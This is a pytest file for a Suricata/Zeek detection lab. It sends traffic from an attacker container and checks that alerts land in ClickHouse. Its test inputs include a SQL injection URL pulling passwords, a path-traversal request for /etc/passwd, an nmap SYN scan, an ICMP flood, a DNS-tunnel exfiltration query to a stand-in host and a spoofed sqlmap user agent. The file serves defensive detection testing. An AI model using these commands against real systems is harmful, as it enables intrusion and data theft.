"""v0.5 live-capture tests: TC-13 .. TC-23.

Real traffic is generated between containers on the lab network; Suricata + Zeek sniff the
target's interface; Vector ships to ClickHouse; tests query ClickHouse.
"""
import json
import os
import re
import time

import pytest

import lab

ATT, CLI, TGT = lab.ATTACKER_IP, lab.CLIENT_IP, lab.TARGET_IP
LOCAL_SIDS = "sid BETWEEN 1000000 AND 1999999"


@pytest.fixture(scope="module")
def ch(lab_ch):
    return lab_ch


def wait_rows(ch, sql: str, timeout: float = 30.0, poll: float = 0.5) -> list[dict]:
    deadline = time.time() + timeout
    while True:
        rows = ch.query(sql)
        if rows or time.time() > deadline:
            return rows
        time.sleep(poll)


def attack(cmd: str):
    return lab.exec_in("attacker", cmd)


# TC-13 -------------------------------------------------------------------------------
def test_tc13_stack_services_running(ch):
    out = lab.status()
    for svc in ("target", "sensor-live", "zeek", "clickhouse", "vector", "attacker", "client",
                "postgres", "api"):
        line = next((l for l in out.splitlines() if l.startswith(svc + " ") or l.startswith(svc + "\t")), "")
        assert "running" in line.lower(), f"{svc} not running:\n{out}"
    assert ch.scalar("SELECT count() FROM system.tables WHERE database='nids' AND name IN ('alerts','zeek')") == 2


# TC-14 -------------------------------------------------------------------------------
def test_tc14_et_open_and_local_rules_loaded(ch):
    stats = lab.ruleset_stats()   # live engine, via unix socket
    loaded = int(stats.get("rules_loaded", 0))
    assert loaded >= 10000, f"only {loaded} rules loaded - ET Open missing? {stats}"
    assert int(stats.get("rules_failed", -1)) == 0, stats
    combined = lab.exec_in("sensor-live", "grep -c 'sid:100000[1-6];' /var/lib/suricata/rules/nids-all.rules").stdout
    assert int(combined.strip() or 0) == 6


# TC-15 -------------------------------------------------------------------------------
def test_tc15_benign_traffic_no_local_alerts_but_is_seen(ch):
    lab.exec_in("client", f"for i in 1 2 3 4 5; do curl -s -o /dev/null http://{TGT}/; done; "
                          f"curl -s -o /dev/null 'http://{TGT}/products.php?id=42'")
    seen = wait_rows(ch, f"SELECT uid FROM nids.zeek WHERE log_type='http' AND src_ip='{CLI}'", 60)
    assert seen, "benign HTTP not visible in Zeek logs - sensor not seeing traffic"
    time.sleep(3)
    bad = ch.query(f"SELECT sid, signature FROM nids.alerts WHERE src_ip='{CLI}' AND {LOCAL_SIDS}")
    assert bad == [], bad


# TC-16 -------------------------------------------------------------------------------
def test_tc16_live_sqli_detected_within_10s(ch):
    t0 = time.time()
    attack(f"curl -s -o /dev/null 'http://{TGT}/products.php?id=1%20UNION%20SELECT%20user,pass%20FROM%20users--'")
    rows = wait_rows(ch, f"SELECT sid FROM nids.alerts WHERE sid=1000003 AND src_ip='{ATT}'", 30, 0.25)
    latency = time.time() - t0
    assert rows, "SQLi alert not found in ClickHouse"
    assert latency < 10, f"alert-to-storage latency {latency:.1f}s >= 10s"
    print(f"\nSQLi alert latency: {latency:.2f}s")


# TC-17 -------------------------------------------------------------------------------
def test_tc17_live_path_traversal_detected(ch):
    attack(f"curl -s -o /dev/null --path-as-is 'http://{TGT}/download?file=../../../../etc/passwd'")
    assert wait_rows(ch, f"SELECT sid FROM nids.alerts WHERE sid=1000006 AND src_ip='{ATT}'")


# TC-18 -------------------------------------------------------------------------------
def test_tc18_live_nmap_syn_scan_detected(ch):
    attack(f"nmap -sS -Pn -n -p 1-200 --max-retries 0 -T4 {TGT}")
    assert wait_rows(ch, f"SELECT sid FROM nids.alerts WHERE sid=1000001 AND src_ip='{ATT}'")


# TC-19 -------------------------------------------------------------------------------
def test_tc19_live_icmp_flood_detected(ch):
    attack(f"ping -c 200 -i 0.01 -q {TGT}")
    assert wait_rows(ch, f"SELECT sid FROM nids.alerts WHERE sid=1000004 AND src_ip='{ATT}'")


# TC-20 -------------------------------------------------------------------------------
def test_tc20_live_dns_tunnel_detected(ch):
    name = "mzxw6ytboi2ggzljnzsxemlomvzgk3tufzxgk3ttnfxgo2lpnyfa.1.exfil-c2.example.net"
    attack(f"dig @{TGT} +tries=1 +timeout=1 {name} A")
    assert wait_rows(ch, f"SELECT sid FROM nids.alerts WHERE sid=1000005 AND src_ip='{ATT}'")


# TC-21 -------------------------------------------------------------------------------
def test_tc21_et_open_rule_fires_on_live_traffic(ch):
    attack(f"curl -s -o /dev/null -A 'sqlmap/1.8#stable (https://sqlmap.org)' 'http://{TGT}/?id=1'")
    # ET SCAN Sqlmap SQL Injection Scan ($EXTERNAL_NET -> $HTTP_SERVERS): proves ET is loaded AND
    # HOME_NET / EXTERNAL_NET are configured so the ruleset can actually fire.
    rows = wait_rows(ch, f"SELECT sid, signature FROM nids.alerts WHERE src_ip='{ATT}' AND sid=2008538")
    assert rows, "ET Open rule 2008538 (sqlmap UA) did not fire - check HOME_NET"


def test_tc21_home_net_is_restricted_to_protected_servers(ch):
    log = lab.compose("logs", "sensor-live", check=False).stdout
    assert "HOME_NET=[172.28.0.0/28]" in log, "sensor not started with lab HOME_NET"


# TC-22 -------------------------------------------------------------------------------
def test_tc22_zeek_protocol_logs_stored(ch):
    http = wait_rows(ch, f"SELECT raw FROM nids.zeek WHERE log_type='http' AND src_ip='{ATT}' "
                         f"AND positionCaseInsensitive(raw, 'UNION') > 0", 60)
    assert http, "Zeek http.log entry for the SQLi request missing"
    assert json.loads(http[0]["raw"])["method"] == "GET"
    dns = wait_rows(ch, f"SELECT raw FROM nids.zeek WHERE log_type='dns' AND src_ip='{ATT}' "
                        f"AND position(raw, 'exfil-c2') > 0", 60)
    assert dns, "Zeek dns.log entry missing"
    conn = wait_rows(ch, f"SELECT count() AS n FROM nids.zeek WHERE log_type='conn' AND src_ip='{ATT}' "
                         f"HAVING n > 0", 90)
    assert conn, "Zeek conn.log entries missing"


# TC-23 -------------------------------------------------------------------------------
def test_tc23_alert_records_are_complete_and_queryable(ch):
    rows = ch.query("SELECT ts, sensor_id, community_id, src_ip, dest_ip, sid, signature, severity, raw "
                    f"FROM nids.alerts WHERE {LOCAL_SIDS}")
    assert len({r["sid"] for r in rows}) >= 5
    for r in rows:
        assert r["sensor_id"] == "sensor-lab-01"
        assert r["dest_ip"] == TGT and r["src_ip"]
        assert r["signature"].startswith("NIDS LOCAL")
        assert r["community_id"].startswith("1:"), r
        assert json.loads(r["raw"])["event_type"] == "alert"
        assert not r["ts"].startswith("1970")
    top = ch.query("SELECT signature, count() AS n FROM nids.alerts GROUP BY signature ORDER BY n DESC LIMIT 5")
    assert top
